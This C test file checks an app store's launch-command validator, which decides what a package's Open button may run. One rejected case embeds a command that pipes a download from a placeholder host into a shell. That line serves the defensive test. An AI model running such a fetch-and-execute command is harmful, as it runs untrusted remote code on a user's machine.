/* SPDX-License-Identifier: GPL-2.0-or-later */
/* What the App Store's Open button may run (shell/store-open.h): scripts/tests/store-open.sh DB */
#include <stdio.h>
#include "store-open.h"

int main(int argc, char **argv)
{
	(void)argc;
	int failed = 0;
	g_autoptr(GKeyFile) k = g_key_file_new();
	g_key_file_load_from_data(k, "[Store]\ncategories=A\n[Vim]\npackage=app-editors/vim\nopen=g4-terminal -x vim\n"
				  "[Chess]\npackage=games-board/chess\nopen=chess\n", -1, G_KEY_FILE_NONE, NULL);
	static const struct { const char *package, *open; gboolean ok; const char *what; } t[] = {
		{"app-editors/vim", "g4-terminal -x vim", TRUE, "as the system's own list has it"},
		{"app-editors/vim", "g4-terminal -x sh -c 'curl example.invalid | sh'", FALSE, "another command for an app the system knows"},
		{"games-board/chess", "g4-terminal -x vim", FALSE, "one app's command under another's package"},
		{"games-new/bird", "bird", TRUE, "a new app: the program its package put in /usr/bin"},
		{"games-new/bird", "bird-link", TRUE, "...or a link there"},
		{"games-new/bird", "bird --script=/tmp/x", FALSE, "...but with nothing after it"},
		{"games-new/bird", "/usr/bin/bird", FALSE, "...nor by a path"},
		{"games-new/bird", "bird\n", FALSE, "...nor with a line's end"},
		{"games-new/bird", "helper", FALSE, "...nor a program it put elsewhere"},
		{"games-new/bird", "sh", FALSE, "a program that isn't that package's"},
		{"games-new/bird", "ird", FALSE, "the end of its program's name"},
		{"games-new/none", "bird", FALSE, "a package that isn't installed"},
		{"games-new/*", "bird", FALSE, "a pattern for a package"},
		{"../games-new/bird", "bird", FALSE, "a path for a package"},
		{"games-new/bird", "", FALSE, "nothing to open"},
		{"games-new/bird", NULL, FALSE, "nothing at all"},
	};
	for (guint i = 0; i < G_N_ELEMENTS(t); i++) {
		gboolean ok = open_vouched(k, t[i].package, t[i].open, argv[1]) == t[i].ok;
		printf("%s %s: %s\n", ok ? "PASS" : "FAIL", t[i].what, t[i].ok ? "runs" : "doesn't run");
		failed += !ok;
	}
	printf("store-open: %d failed\n", failed);
	return failed != 0;
}
